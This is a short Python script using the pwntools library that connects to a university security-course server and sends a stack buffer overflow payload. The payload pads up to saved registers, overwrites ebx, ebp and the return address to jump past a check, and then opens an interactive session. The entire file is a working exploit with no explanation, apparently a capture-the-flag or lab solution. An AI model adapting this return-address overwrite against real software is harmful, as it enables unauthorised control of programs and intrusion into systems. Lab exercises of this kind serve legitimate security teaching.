from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23155

s = remote(SERVER, PORT, timeout=9999)

buffer = 0xffffcf10

ebx = 0xffffcf34

offset = ebx - buffer

ebx_value = 0x804a000

ebp_value = 0xffffd158

address_end_of_if = 0x080487d9

payload = b'A' * offset + p32(ebx_value + 0x1) + p32(ebp_value) + p32(address_end_of_if)

s.sendline(payload)

s.interactive()